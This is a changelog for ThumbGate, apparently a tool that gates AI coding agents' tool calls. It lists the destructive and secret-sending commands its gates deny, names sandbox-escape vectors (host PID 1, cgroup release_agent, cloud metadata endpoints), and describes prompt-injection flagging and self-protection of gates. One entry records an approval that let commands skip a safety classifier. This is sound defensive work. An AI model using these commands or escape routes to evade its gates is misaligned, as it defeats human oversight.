  - `.env` gates match `.env` file names only, never `os.environ` or `process.env`.
  - `thumbgate init` adds `.thumbgate/` to `.gitignore` (creating it in a git repo that has none).
  - Feedback captured over MCP lands in the repo the agent is working in: hooks keep the active project current, and capture uses it when fresh.
  - New `thumbgate effect`: lessons retrieved (now including MCP retrieve_lessons) vs. repeat mistakes, and blocks later overridden, reported as likely false positives.
  - Warnings are one short line (about 300 characters); reasoning stays in the log (`THUMBGATE_VERBOSE_WARNINGS=1` restores it inline).

## 1.57.1

### Patch Changes

- 5008697: Auto-approve in Claude Code auto mode: a ThumbGate "allow" also skips the auto-mode classifier (tested on Claude Code 2.1.332), so a 👍 on `git checkout -b feature` was letting `git checkout -- .` run past a classifier that would have stopped it. git commands that can discard work (`checkout`, `restore`, `reset`, `stash`, `rebase`, `switch`, `commit --amend` and similar) now only match the exact command you gave 👍, `curl -k`/`--insecure` is never auto-approved, and the approval reason says when the classifier was skipped.

## 1.57.0

### Minor Changes

- f378ded: Opt-in streamed lesson retrieval: `THUMBGATE_RETRIEVAL_SCAN=auto` (or `streamed`) reads the whole memory log in 1 MB blocks and keeps a bounded pool of the best older matches, so a strong lesson older than the newest 5,000 lines or 4 MB is no longer unreachable. Default stays the tail read. Measured on a 39.5 MB, 100,000-lesson log: about 130 ms with peak buffer about 1 MB.

## 1.56.1

### Patch Changes

- 1f3a9fc: Add /compare/stacktrace (ThumbGate vs Stacktrace, claims quoted from Stacktrace's own pages) and a NeMo Guardrails FAQ entry on /compare.
- aa0c7b4: New learn page: /learn/post-quantum-signed-agent-receipts (ML-DSA receipt signatures, inspired by FortiOS 8.0.1).
- 7d5005c: Analytics: /udemy now loads Plausible and tg-analytics.js, /install loads tg-analytics.js, and www.thumbgate.ai reports to the thumbgate.ai Plausible site instead of the old Railway host.

## 1.56.0

### Minor Changes

- 8c03437: Opt-in post-quantum receipt signatures. `thumbgate receipts keygen --pq [ml-dsa-44|ml-dsa-65|ml-dsa-87]` adds an ML-DSA (NIST FIPS 204) key; every new receipt is then signed with ML-DSA as well as Ed25519 (hybrid), so a receipt stays checkable if either algorithm falls. Check with `thumbgate receipts verify --pq-pubkey <public.pem> [--require-signed]`. Needs Node 24.6+ with OpenSSL 3.5 and uses only `node:crypto`; older Node says so instead of signing. Older ThumbGate versions report ML-DSA-signed entries as edited, so auditors should check with this version or newer.

### Patch Changes

- 2eb28e6: Clearer Free-tier cap message: when a 4th learned rule is saved, the CLI now says it is not enforced on Free, that built-in blocks still apply, and that Pro keeps every learned rule active.
- 7919c6e: README: state that the Claude Code PreToolUse gate also covers mcp\_\__ tool calls (matcher `._`).

## 1.55.1

### Patch Changes

- 501d806: Homepage: footer and offer link rows get 24px tap targets on phones (WCAG 2.2 SC 2.5.8).
- cdc97c1: token-shunt gate: stop denying bounded reads. `~` and `$HOME` paths are expanded before sizing the file, `head -60` / `tail -60` count as bounded like `-n 60`, and an unknown file size is now a warning instead of a deny.

## 1.55.0

### Minor Changes

- ea7f192: Opt-in auto-approvals from thumbs-up: `npx thumbgate auto-approve on` makes a tool call you gave a thumbs-up skip Claude Code's permission prompt next time (`permissionDecision: "allow"`). It only upgrades calls every ThumbGate check already let through, so hard blocks still win; a later thumbs-down on the same pattern revokes it; chained shell commands, `sudo`, `rm`, force-push, `git reset --hard`, `node -e` and `Write` are never auto-approved. `npx thumbgate auto-approve status` lists what you have taught it.

## 1.54.1

### Patch Changes

- 2ef3154: `npm i -g thumbgate` now refreshes the hooks' cached copy in `~/.thumbgate/runtime`, and `thumbgate doctor` warns when that copy is older than the installed package.
- 9246642: The anonymous CLI ping now names how ThumbGate was installed (`npm` or `git-clone`) when no source was set, and the homepage labels the install command for visitors arriving from a Bluesky link. Telemetry opt-outs are unchanged.

## 1.54.0

### Minor Changes

- f860d5d: Receipts can be signed with Ed25519, so an auditor can check them with a public key and no shared secret. `thumbgate receipts keygen` writes a private key to `~/.thumbgate/receipt-signing-ed25519.pem` (owner-only; or set `THUMBGATE_RECEIPT_ED25519_KEY`), and every new receipt then carries `ed25519KeyId` and `ed25519Signature` over its `entryHash`. `thumbgate receipts pubkey` prints the public key, and `thumbgate receipts verify --pubkey public.pem [--require-signed]` reports `bad_signature`, `signed_by_other_key` or `unsigned`. Without a key, receipts are unchanged.
- 747629a: Action receipts are now tamper-evident. Each receipt in `action-receipts.jsonl` carries `seq`, `prevHash` (the hash of the receipt before it) and `entryHash`, so an edited, deleted, inserted or reordered receipt shows up. `thumbgate receipts verify` checks the ledger and exits 1 when it is broken. Each receipt also records `ruleId` (the gate or rule that decided) and `policy`: the ThumbGate version, a SHA-256 of every gate in force and the gate count. Receipts written before this change still read and verify as legacy lines. Cutting receipts off the end of the file can't be detected from the file alone, so keep the head hash that `verify` prints somewhere else.

### Patch Changes

- 979e59c: Pricing page: say that free blocking runs locally with no cloud service needed, a common question right before Pro checkout.

## 1.53.0

### Minor Changes

- 3880eb8: New `thumbgate sync-hosted` command pulls thumbs-up and thumbs-down feedback recorded through the hosted connector (claude.ai chats, Claude Desktop, Claude projects, cloud sessions) into the local store, so it becomes the same lessons and gates as feedback typed in a local session. Each hosted event is imported once, only into the matching project (or any project when it has none), and a failed import is retried on the next run. `session-start` runs it in the background when an operator key is configured; `THUMBGATE_HOSTED_SYNC=0` turns that off. See `docs/guides/feedback-everywhere.md`.

### Patch Changes

- 950ef21: Homepage: both hero buttons and a "See the 2-minute demo" link now sit above the fold on phones, the fine print moves below the install steps, the live GitHub/npm adoption line sits next to the buttons, and the analytics banner is a slim bottom bar on phones so it no longer covers the buttons.

## 1.52.0

### Minor Changes

- 46b19b5: ThumbGate hooks for the Claude Agent SDK. `thumbgateHooks()` from `thumbgate/adapters/claude-agent-sdk/index.js` (TypeScript types included) and `thumbgate_hooks()` from the copy-in Python helper plug into the SDK's `hooks` option. PreToolUse runs the same gate check as the Claude Code hook. PostToolUse redacts secrets from tool output through `updatedToolOutput` and flags text that reads like instructions to the model (prompt injection) with `additionalContext`, or removes it with `injection: 'strip'`. `thumbgate sdk-bridge` is the stdin bridge the Python helper calls.
- 64a8450: Learned rules are now tested against reworded versions of the command before they are saved. After a thumbs-down on `rm -rf ./build-cache`, ThumbGate tries 11 rewordings (`rm -fr`, long flags, `find -delete`, `shutil.rmtree`, `fs.rmSync`, `rsync --delete` and more). When some get past the learned text, it records what the command does (delete this path, force-push this branch) so the rule catches them too. Matches through that recorded intent warn for now; set `THUMBGATE_INTENT_GATES=enforce` to block them. `thumbgate rule-test --command "<cmd>"` shows the table. Turn it off with `THUMBGATE_RULE_MUTATION=0`.
- 4798ec0: Two new commands for running Claude unattended. `thumbgate verify-stop` is a Stop hook: when the agent says it is done, it runs the check in `.thumbgate/verify.json` (for example `npm test`) and sends any failure back so the agent keeps working, at most 3 rounds per session. A tree that already passed is not checked twice. `thumbgate ralph init` sets up a Ralph loop starter in the current repo: `PROMPT.md`, `prd.json`, `progress.txt`, `ralph.sh` (a fresh agent run per task until `<promise>COMPLETE</promise>`) and `.thumbgate/verify.json` with a detected test command. It also adds the verify-stop hook to `.claude/settings.json` and keeps the hooks already there. Both are opt-in. The Ralph loop is Geoffrey Huntley's technique.

### Patch Changes

- ce5002c: Owner console: add `browserConfirmedVisitors`, the visitors who sent at least one event through the browser beacon. Server-side page views count every HTML fetch, crawlers included, so this is the number to compare with GA4 and Orion.
- 57d6d7f: robots.txt now keeps every named crawler (Googlebot, Bingbot, ClaudeBot and the rest) out of /checkout/ and /v1/billing/, since a named group ignores the \* rules. The homepage status-line panel no longer clips its caption against a second border.

## 1.51.0

### Minor Changes

- a2d124b: New `thumbgate improve`: a daily self-improvement cycle. Each learned gate is checked against its own evidence. A block gate that would have blocked earlier safe actions, or that a person overrode in a third of 6+ fires, is proposed for warn; a warn gate that keeps firing, is never overridden and has strong trigger evidence is proposed for block. Gates change only with `--apply`; `THUMBGATE_SELF_TUNE=apply` applies tightening on its own but never loosens a gate. Hand-made gates are never changed, and the agent unlocking its own block does not count as an override. Each cycle appends a daily snapshot of the repeat-miss rate to `self-improvement-history.jsonl` so the trend is measurable. `session-start` starts the cycle in the background once a day and tells the agent what the last cycle found; `THUMBGATE_SELF_IMPROVE=0` turns that off.

  The local dashboard gets a Self-improvement panel: the repeat-miss rate, its trend across daily checks, and the gate changes the last cycle proposed or made.

### Patch Changes

- c838312: The shipping-claim check ignores negated and quoted words and a "Live at <time>" reading label, and agent-to-agent messages are no longer treated as second chat bubbles.

## 1.50.1

### Patch Changes

- fda20dd: Reading a file locally no longer gets a hard deny just because a line in it looks like a secret assignment (the "Likely secret assignment" heuristic, often a test stub such as `token: 'stub-token-for-unit-tests'`). The Read tool, and Bash `cat`/`sed`/`grep`/`head` with nothing that reaches the network, now warn instead of denying in the default mode. `THUMBGATE_STRICT_ENFORCEMENT=1` keeps the old deny. High-confidence key patterns (AWS, GitHub, Stripe live, private keys, JWTs), secret files such as `.env`, and any command that sends the file stay denied in every mode. Fixtures in `tests/read-only-file-precision.test.js`.

## 1.50.0

### Minor Changes

- 84c88ea: Add `npx thumbgate decision-check`: runs 32 sample commands through the default gates of a fresh install (nothing is executed, learned rules and state are untouched) and prints allow, warn or block for each. The stop-Claude-Code-deleting-files guide now shows `find -delete` as a warning and links the command.

### Patch Changes

- 177b78e: During the Black Friday offer, the server creates the Stripe coupon at startup (and every 10 minutes) instead of waiting for the first buyer, and /health reports the coupon plus a Stripe invoice preview of the discounted first-year Pro price.
- 7a15770: Link the free Udemy course from the Claude Code hooks guide with a tagged referral link, and check guide pages for the referral code.

## 1.49.2

### Patch Changes

- c18cb29: `thumbgate init` no longer deletes a working hook whose path starts with `~/` (for example `python3 ~/.claude/hooks/standing-orders.py`): it expands `~` like the shell before deciding a file is missing, and never judges `~otheruser/` paths. The status line's "Latest mistake" / "Latest lesson" stamp now uses your local 12-hour time ("Nov 27, 2:47 PM") instead of UTC 24-hour.

## 1.49.1

### Patch Changes

- b726b01: Authenticated database reads no longer get a hard deny by default. When a secret environment variable is only the request's credential (`curl -H "Authorization: Bearer $ACCESS_TOKEN" https://…/rest/v1/orders`, `-u "app:$DB_PASSWORD"`, a literal SQL-over-HTTP query body) the secret-exfiltration gate now warns instead of denying, and `PGPASSWORD="$DB_PASSWORD" psql …` (a variable, not a pasted password) warns instead of denying. `THUMBGATE_STRICT_ENFORCEMENT=1` keeps the old deny. A secret in the body, URL or any other header, an `@file` body, a form or upload, PUT/PATCH/DELETE, command substitution, a pipe into another network tool, and literal database passwords stay denied in every mode. Synthetic fixtures in `tests/db-read-precision.test.js`.
- ac06baa: A thumbs-down hold no longer refuses read-only calls, and "fix it" releases it. Past-mistake notes appear only when they are about the call, once per session.
  Injected lessons no longer quote the user's message back, pasted markup is stripped, and a lesson holding an email address or phone number is only shown when the call is about it.
  The claim gate's Stop message is one line with no attached lessons, and current Claude Code shows it as hook feedback instead of a hook error.

  A thumbs-down hold now covers the command that acted, not the setup in front of it (a shared credential export no longer holds unrelated commands, and adding one no longer slips past a hold).

- 7764945: `thumbgate doctor` now sends an anonymous `cli_doctor_pass` or `cli_doctor_fail` event (off with `THUMBGATE_NO_TELEMETRY=1` or `DO_NOT_TRACK=1`), and telemetry analytics reports `cli.quickStart`: installs that ran init, how many of those later got a passing doctor, and the completion rate.
- fc5c4ce: Self-protection: an edit that only adds a PreToolUse command hook is now put to the owner as one approval prompt in Claude Code (gate-check path). Removing, replacing or weakening hooks is still refused.
- 0147e85: A thumbs-down on a real tool call now becomes a rule. The promoter read the command from `lastAction.command`, where capture records it, instead of falling back to the person's prose and skipping every attempt as inert.
- 3f4ca09: Status line and dashboard agree on the project: a folder moved to the Trash is never "this project" (falls back to the last real project, or All projects), the status line names the project and where it lives, the dashboard gates line shows global + this project's own gates adding up to the Active gates card, and the local dashboard names the same tier as the status line.
- 8bf9746: A thumbs-down now says its lesson is advice only until a gate is built from it, instead of promising that prevention rules will auto-update.
- 3086d36: The package description, README and homepage lead with "blocks risky actions and unchecked claims" and no longer promise that ThumbGate learns or improves the agent.

## 1.49.0

### Minor Changes

- 6a64b2c: New `thumbgate export-rules` command. It writes this project's learned rules (live auto-promoted gates, claim rules and prevention rules) to `.claude/rules/thumbgate.md`, a marked block in `AGENTS.md`, or both. Cloud agents that never run ThumbGate hooks, such as claude.ai projects, Claude Code on the web, Codex cloud and Cursor background agents, then follow the rules from the repo. Output is redacted and deterministic. `--check` exits 1 when stale, and `session-start` refreshes a file that was exported before.
- 5407031: A thumbs-down saying a denied action was retried without your yes now becomes a gate that refuses the identical call until you take another turn. Prose-only feedback returns gatePrompt, asking for a tool and condition.
- 38c5f24: Gate shell commands that skills and slash commands run while they load. Claude Code 2.1.332 added the `PreSkillShellCommand` hook, and PreToolUse never fires for these commands. `npx thumbgate init` now wires `thumbgate skill-shell-gate` there when the installed Claude Code supports it, and the MCP server adds it to older installs on start. It runs the same gate-check engine, warns by default (law 12), and blocks with `THUMBGATE_SKILL_SHELL_GATE=enforce`.

### Patch Changes

- b9f9844: Black Friday offer: Pro checkouts between Fri Nov 27 and Mon Dec 1 11:59 PM ET get 40% off the first year applied automatically, with a self-hiding banner on /pricing.
- 20c7461: The homepage has a "What stays under your control" table, and the privacy page now says what releases up to 27 November 2026 send in a learned-rule ping and that `DO_NOT_TRACK` alone does not stop their install ping.
- bab0f47: Ship scripts/pii-scanner.js: `thumbgate export-rules` requires it and crashed from the npm package.
- ffcbd69: Google Analytics now measures the whole checkout funnel on thumbgate.ai. Every public page, including /pricing, /guide, /checkout/pro and /success, loads one Google tag for the ThumbGate property (G-QKENZBW1V8); the ApplyOps id (G-SZR5039QN4) a stale variable still carried is refused. /checkout/pro sends begin_checkout and a Stripe-verified /success sends purchase with the session id as the transaction id. Consent Mode v2 keeps advertising storage denied, starts analytics storage denied in the EEA, UK and Switzerland, and follows the site's analytics banner; GPC/DNT visitors and private pages get no tag. The homepage Pro click is now checkout_cta_click so begin_checkout is counted once.
- 2d8ff43: Git hook install from a linked worktree now writes the main checkout hook paths into the shared config.
- ed33899: Lesson search now says whether a lesson is proven enforced (a blocking gate built from it) or advice only, and counts later thumbs-downs that match it, labelled as a text match.
- 60c6e15: MCP tools that return a list (such as `retrieve_lessons`) now send it as `structuredContent.results`, so clients no longer reject the call. The text block is unchanged.
- 56d2a7a: The outbound mail rule no longer refuses a command that only writes text into a notes file with echo or printf.
- 95f9d84: The owner-profile outbound-post rule no longer refuses a page read or a literal form lookup on a site listed in the rule's `ownHosts`. Anything it cannot read in full stays refused.
- afedb68: A folder without a project `.mcp.json` no longer reports "RAG wiring: ERROR" when feedback capture works; it shows one warning line with the command to run.
- f9b9c92: The outbound email gate no longer treats mcp**claude-code-remote**send_message (an agent reporting back to its project) as an email send.
- efbad9c: The spend guard no longer hard-blocks read-only web research. WebFetch, WebSearch and MCP fetch/search tools that read documentation, forum or blog pages mentioning billing, checkout, plans or upgrades are allowed. Live payment hosts (Stripe Checkout, Payment Links, billing portal, Apollo app, Paddle, PayPal) and commerce paths such as `/checkout` or `/billing` on product sites stay denied, and a fetch that sends a body or a write method still gets the full rules.
- 9319afc: New guide at /guides/stop-claude-code-deleting-files: what ThumbGate denies by default, how a thumbs-down turns a delete into a warning and then a block, and which deletes it does not catch.
- b742ac8: Only a typed thumbs-down or a real correction creates a mistake. New requests and subagent reports are no longer recorded as an ignored instruction.

## 1.48.0

### Minor Changes

- c56bbb5: Add `npx thumbgate control`: a read-only report of where ThumbGate keeps your data (project store, older stores, machine-wide files, with sizes), whether the anonymous usage ping is on, where it goes, the exact fields it carries, and how to turn it off (`THUMBGATE_NO_TELEMETRY=1` or `DO_NOT_TRACK=1`). It writes nothing and sends nothing. `--json` for machine output.

### Patch Changes

- bb320fc: The setup guide has "Signs you need this" and "Your first week" sections, and no longer says a thumbs-down never blocks on first run.
- c359a9e: The README now walks through a first gate for Claude Code, from install to the block to a passing doctor, with output from a real run.
- 3020ac4: Privacy fixes: `DO_NOT_TRACK=1` now also stops the `cli_init` ping, and telemetry no longer sends the id of a learned or hand-written gate (a learned id contained words from the blocked command). Only ids of gates that ship with ThumbGate are sent; others are sent as `learned` or `custom`.

## 1.47.2

### Patch Changes

- fd46301: DPO export is usable on a local install. "All projects" on the local dashboard now includes your main `~/.thumbgate` store, even when the dashboard was started in a folder with its own `.thumbgate`. `thumbgate capture` run inside Claude Code records the command or reply you judged, a late history import reads the transcript at its own thumb, and `capture_feedback` asks callers without a transcript to send the action.
- 820acbe: Free users on the local dashboard now see "Free plan" with an upgrade link instead of "Pro License Active". Every free-tier limit in the dashboard (DPO export, search) shows a clickable "Upgrade to Pro" link, and the Lessons page says lesson search is a Pro feature instead of "live data temporarily unavailable".

## 1.47.1

### Patch Changes

- 72eafd1: Fix the dashboard's DPO download. The project picker script was served as `application/octet-stream`, so browsers refused it and the dashboard failed to connect. A link naming a project with nothing recorded now moves to the project that has data. Download now saves one file with DPO pairs and a KTO list: one `{ prompt, completion, label }` row for every 👍/👎 that recorded the request and the agent's action, so feedback without a written correction is no longer lost.
- 7cab346: A thumbs-down from the Claude Code hook or MCP capture_feedback now stores the real rejected action and the turns before it, read from the transcript that proves the session. The strict DPO export also finds source records kept in feedback-log backups.
- fb24701: The homepage no longer shows an old version number on its recorded demo and status line; the only current version on the page is the released one, and a test fails if another appears.
- 005a018: The homepage install block and the install page link the free Udemy video course, with their own utm_medium so the traffic can be counted.

## 1.47.0

### Minor Changes

- e544c8b: New `thumbgate gate-audit` command replays every learned rule against past allowed actions and reports false fires, the sample size, a 95% upper bound on the false-fire rate and an evidence label (none, weak, strong, fires-on-safe-actions). Newly promoted block rules now keep that audit on the rule. Idea from arXiv 2611.26450, which reports its compiled circuits' false triggers as a count over a large held-out sample.
- f2d5171: A `git commit` that would add a provider key, token or private key to history is now denied by the secret guard, with a message naming the file and no key in the text.

### Patch Changes

- 87615f1: Owner console: new Leads tab (`/v1/admin/leads`) lists the emails captured on the install page and by the CLI subscribe prompt, newest first, without IP address or user agent.
- 55138a0: Public pages now ask before loading Microsoft Clarity or Orion. Nothing loads until the visitor presses Accept; Decline or a later withdrawal sends Clarity's consent withdrawal and stops Orion. The privacy page has an "Analytics choices" link.
- 7974666: Feedback capture keeps the action's command or input in lastAction (bounded to 400 characters, secrets redacted), and the capture_feedback tool schema documents lastAction, so a thumbs-down records what the agent actually ran and can become a DPO pair.
- 10be7c5: Local dev and test servers (localhost, 127.0.0.1, [::1]) no longer get the Clarity tag, and loopback pages are left out of the /admin Visitor behavior tables.
- 28c2e82: DPO export also pairs a thumbs-down whose action is the failed command or the last agent reply in its conversation, reports drop reasons in the API and dashboard, and adds a fixed self-test the production proof runs instead of requiring the operator's store to hold a pair.
- f5d664d: DPO export pairs only a thumbs-down with its own action and prompt window to a corrective action on the same task, and reports every dropped record with a reason.
- b3f4494: Homepage: say that ThumbGate decides before a command runs, with the limits kept. Privacy page: list exactly what optional CLI telemetry sends.
- 8948db2: The Google tag the server adds to the marketing pages now also configures a second Google Analytics 4 property (G-QKENZBW1V8), so page views and the existing begin_checkout event reach both properties through one loader. It stays behind the Global Privacy Control and Do Not Track suppression. `THUMBGATE_GA_EXTRA_MEASUREMENT_ID` replaces the id; the value `off` removes it.
- 734dccc: Thumbs-down holds now say how to get out: `npx thumbgate holds` lists, releases (`release`) and turns off (`off`, `on`) only the hold, repeated thumbs-downs are one hold, and the first hold explains the exits. README and the guide gain a "Holds" section.
- 9be4dc7: The first thumbs-down in a project now explains what a hold is, how to say "go ahead", and `thumbgate holds off`. `thumbgate doctor` lists current holds and the command that clears them. The guide has a "Stuck? Do this" box.
- b7dde66: The hourly production deploy no longer re-uploads a commit that an earlier hourly run already sent to Railway in the last 3 hours, so a deploy that Railway holds in its queue isn't replaced by an identical copy.
- c9f8df9: The /learn page and the README link the free Udemy course, so course traffic from our own pages can be counted.
- a8301ef: Landing page: the sticky nav now has an "Install free" link next to "Get Pro", so a visitor who scrolls back to the top finds the free install without hunting for it.
- 70dc157: Add the Orion visit-analytics tag to public pages, allow it in the CSP, and say so on the privacy page.
- 290c4fe: Production deploys run once an hour from the head of main instead of on every push, so Railway's 40 to 60 minute queue no longer replaces each deploy before it goes live.
- 6f25936: Billing source diagnostics no longer call a missing revenue ledger a broken source when nothing has been sold yet. With no Stripe or marketplace key in the key store, the warning is now `revenue_ledger_empty` ("No revenue events recorded yet; the revenue ledger is created by the first paid checkout."). `revenue_ledger_missing` still fires when paid keys exist but the ledger does not.
- 8948db2: Serve the shared analytics helper at /tg-analytics.js and the host matrix page at /host-matrix, send pricing_view and matrix_view page-view events (with campaign tags kept in session storage), and send page views to the second Google Analytics property. The privacy page lists what is stored.
- f36848e: Added `npm run check:version-truth`: one check that fails when package.json, the git tag, npm latest, the live /health version and the top CHANGELOG heading disagree. The release workflow runs the offline form on every publish; the npm strategy and release rules are in docs/npm-strategy.md.

## 1.46.0

### Minor Changes

- e180676: New `thumbgate assurance-report` command: one Markdown (or `--json`) report from your local decision log covering what agents tried, what was stopped or flagged, the rules to fix first (ranked by severity times hits), what people decided (thumbs and overrides), and the evidence behind each number (log path, SHA-256, rule catalog versions, sample entry ids).

## 1.45.3

Never published to npm (its publish failed the package size check); these changes ship in 1.46.0.

### Patch Changes

- dfbbff2: thumbgate.ai's sitemap now gives each page a `<lastmod>` taken from the page's own JSON-LD `dateModified` (or `datePublished`), so answer engines can see which pages are fresh. `/llms-full.txt` now serves the long-form `llm-context.md` instead of a 404.
- 9f0ec2c: `thumbgate dashboard --open` from a folder with no git remote now opens on all projects instead of pinning that folder as a project.
- 5b3dc08: Add thumbgate.ai/demo: a five-chapter walkthrough (install, built-in block, thumbs-down, learned gate, team pilot) with real CLI output, a cost-of-repeats calculator and the team pilot form. /pilot now fills its canonical URL and analytics placeholders like every other marketing page.
- 16582c8: The PreToolUse hook is about twice as fast (about 255 ms down to about 135 ms per tool call in our benchmark). It now asks git for the repo root once per tool call instead of about 20 times, keeps project identity in a small cache file between hook runs, finds executables on PATH without spawning `which`, uses Node's compile cache on Node 22.1+, and refreshes the learned intervention policy at most every 5 minutes instead of on every audited call.
- a6c4377: A hard-block gate now still denies when an earlier gate is demoted to a warning. A pending PR-thread check left by another repo used to hide `terraform destroy`, force-push and similar denies, and it no longer applies from a folder outside any git repo; Claude `gate-check` and Cursor `cursor-gate` both deny. The hook runtime now keeps up with npm: `thumbgate init` refreshes an older cached runtime instead of printing "already configured", a finished update no longer blocks a newer release for 24 hours, and the hook shim checks npm once a day itself (opt out with `THUMBGATE_NO_AUTO_UPDATE=1`), so runtimes older than 1.43.1 catch up too.
- d0d6668: Homepage hero now shows what 1.45 does: one typed thumbs-down holds the command until you say "go ahead", a second one makes it a deny, and terraform destroy, kubectl delete and aws s3 rm are denied on a fresh install. The hero transcript and status line are real captures from the published 1.45.1 package.
- 821083b: Self-protection now covers the learned-rule store. An agent can no longer `rm`, truncate, `sed` or `Write` over the gates a thumbs-down promoted (`auto-promoted-gates.json`), the claim rules, the send holds, `prevention-rules.md` or the feedback log in `.thumbgate/`, `.thumbgate-compat/`, `~/.thumbgate/projects/<name>/` or `.claude/memory/feedback/`. These writes hit the `self-protect-config` hard floor, which no bypass env lifts. Reads stay allowed, ThumbGate's own code still writes the files, and an operator can still grant a scoped, time-limited approval with the `approve_protected_action` MCP tool.
- fb855e1: Model routing now says whether a task needs a reasoning step. Routine edits, tool loops and sub-agent work get `reasoningMode: "instruct"`; debugging, architecture and hard algorithmic or math work get `"thinking"`, and so does a task that failed twice without it. New local family `THUMBGATE_LOCAL_MODEL_FAMILY=mellum` maps roles to JetBrains' open-weights Mellum2.1 Instruct and Thinking models (Apache 2.0).
- 300b1f7: The /pilot page now explains how a 30-day team pilot runs (one repo, the team's thumbs decide, an `npx thumbgate inventory` evidence report, a day-30 decision), and a new learn page compares DXC Frontier Code Assurance with pre-action gates.
- e8e1659: Privacy page now says exactly what Clarity does: no consent signal is sent and there is no banner.
- fe45106: `thumbgate cfo`, `north-star` and the telemetry sync now honor `NO_PROXY`. Behind an HTTPS proxy they used to send every hosted request through it, including requests to localhost or internal hosts listed in `NO_PROXY`, which made those reads fail and fall back to local data.
- f31ae67: Terms of Service and Support now say the $499 Hardened Workflow Gate is no longer offered and that its terms and refund rule apply only to orders placed before November 25, 2026.

## 1.45.2

### Patch Changes

- e28ac60: The Cursor shell gate no longer points at one install's folder. `thumbgate init --agent cursor` used to write `node <install>/scripts/cursor-shell-gate.js` with `failClosed: true` into the user-wide `~/.cursor/hooks.json`; when that npx cache or checkout went away, every shell command in every Cursor project was blocked. It now writes the same portable runtime command as the other hooks (`thumbgate cursor-gate` through the shim or pinned `npm exec`). Existing installs are moved over on the next ThumbGate MCP server start or shell command, in place, keeping other hooks untouched. `thumbgate cursor-gate` now fails closed on an internal error, like the script it replaces, instead of allowing the command.
- 232eaf1: A thumbs-up now does more than lift a thumbs-down hold: it records the approved action (tool and command or post) in the send-gate state, a repeat thumbs-up on the same pattern raises its count, and the agent is told which action was approved. Works from Claude Code's prompt hook and Cursor's `beforeSubmitPrompt` hook.

## 1.45.1

### Patch Changes

- 2076ea4: `thumbgate init --agent cursor` now wires the whole thumbs-down loop into `~/.cursor/hooks.json`: beforeSubmitPrompt (a typed thumbs-down places the hold before the next tool call), beforeMCPExecution (MCP chat sends go through the holds and send rules), the after\* recorders and the stop claim check. Before, it wired only beforeShellExecution, so a thumbs-down typed in a Cursor set up with npm held nothing.

  Existing Cursor installs repair themselves: on the next ThumbGate MCP server start or the next shell command in Cursor, `scripts/cursor-self-heal.js` adds the missing hooks to `~/.cursor/hooks.json`. It acts only when that file already holds ThumbGate's shell gate, never writes to stdout, adds each hook once, and is off with `THUMBGATE_DISABLE_CURSOR_SELF_HEAL=1`. Restart Cursor to load the new hooks.

## 1.45.0

### Minor Changes

- c717862: New `thumbgate desktop-snapshot [--json] [--limit=N]` prints one read-only JSON snapshot (`thumbgate.desktop-snapshot/v1`: blocked and warned totals, recent blocks, recent thumbs-downs, rules, plan) for desktop and menu bar apps. `adapters/claude-desktop-app/` adds ThumbGate Desktop, a Claude artifact you install as a Mac or Windows app that reads it, plus a learn page at `/learn/claude-artifact-desktop-apps`.
- ea61d6b: A thumbs-down now blocks before the next action, not after it, in Claude Code and Cursor.
  - One thumbs-down from a person holds the action that drew it. After a chat or colleague post, every new post is refused until the last bubble is edited in place; after a shell command, the same command is refused until the person says "go ahead" or gives a thumbs-up. Holds expire after 24 hours. Off with `THUMBGATE_SEND_GATE=0`.
  - Chat posts and edits are refused when they contain a raw URL or "I do not know", and a second new bubble in the same chat within 15 minutes is refused (`THUMBGATE_CHAT_BUBBLE_WINDOW_MIN`).
  - One thumbs-down on an unchecked status claim (sign-in refused, host down, ticket blocked, deployed, fixed) writes a rule for that whole kind of claim. It used to take two thumbs-downs worded the same way. A learned claim also needs the check's output in the reply, not only a tool call.
  - The status-claim gate now runs by default inside `thumbgate claim-stop-check`, ahead of the completion-claim gate. Off with `THUMBGATE_CLAIM_GATE=0`.
  - The Cursor plugin adds `beforeMCPExecution` (so chat sends through MCP tools are gated), `afterShellExecution`/`afterMCPExecution`/`afterAgentResponse` recording, and a `stop` hook that sends one follow-up when a reply makes an unchecked status claim. Cursor hooks now resolve the project from `workspace_roots`, not the plugin directory.
  - `aws s3 rm` and `kubectl delete` are denied in every form, not only with `--recursive` or for namespaces.

## 1.44.0

### Minor Changes

- d329c36: Hosted connector at thumbgate.ai/mcp records thumbs feedback from claude.ai, Claude Desktop, Claude projects and cloud sessions: the MCP `initialize` result now tells the model to call `capture_feedback` on a thumbs-up or thumbs-down, and OAuth sign-in survives a redeploy (durable, digest-only store) and supports refresh tokens.
- db6c1ce: Five new default gates encode the boundary rules from Anthropic's Siren sandbox-escape evaluation: `sandbox-escape-host-breakout` (host PID 1, leaked file handles, host root mounts, core_pattern, cgroup release_agent), `sandbox-node-control-api` (container engine sockets, Docker TCP API, kubelet), `sandbox-cloud-identity-read` (cloud metadata endpoints and Kubernetes service account tokens, through Bash, Read or WebFetch), `sandbox-privileged-container` and `sandbox-host-persistence` (both need approval). 18 of 20 escape commands passed the previous defaults; all 20 are now stopped and ordinary container work still runs. A sixth gate, `app-store-review-withdraw` (block, single-use owner override), stops an agent from cancelling or deleting an App Store review submission, which sends the app to the back of the queue. New learn page: /learn/siren-agent-sandbox-escape-gates.

### Patch Changes

- 6a1608b: Cline, OpenCode and Amp are now labelled in plain words as advisory or feedback capture only, on the site, in the README-linked docs and in the adapter files; a test captures what init writes for each and fails if a page says ThumbGate blocks or intercepts calls on them.
- 1079b83: Clarity: add the checkout_click handler only to pages that link to Pro checkout, so form-only pages such as /partner-intake stay free of checkout references.
- da4a8cf: Microsoft Clarity now records a `checkout_click` event when a visitor clicks a Pro checkout link, and the site no longer guesses analytics-cookie consent from the browser's time zone: it sends no consent signal and leaves Clarity's own Consent Mode in charge for visitors in the EEA, UK and Switzerland. The owner console gains a Sources tab (`/v1/admin/sources`) with one tile per source (Plausible, Google Analytics, Clarity) and the funnel (visitor, install, first block, Pro checkout click): the last event time, or "no data yet" where there is none.
- 297ef1b: Adds a test that records, with no enforcement change, that in default mode a git commit with a staged fake AWS key is not denied (only the task-scope warning), that rm -rf ~/ is denied and that rm -rf ./src is not.
- 917910c: The Cursor shell hook now fails closed: if ThumbGate cannot check a command (bad input, engine error, no answer from the plugin script), the command is denied instead of allowed, and every Cursor hook entry ThumbGate ships or writes sets failClosed so Cursor also blocks when the hook crashes or times out.
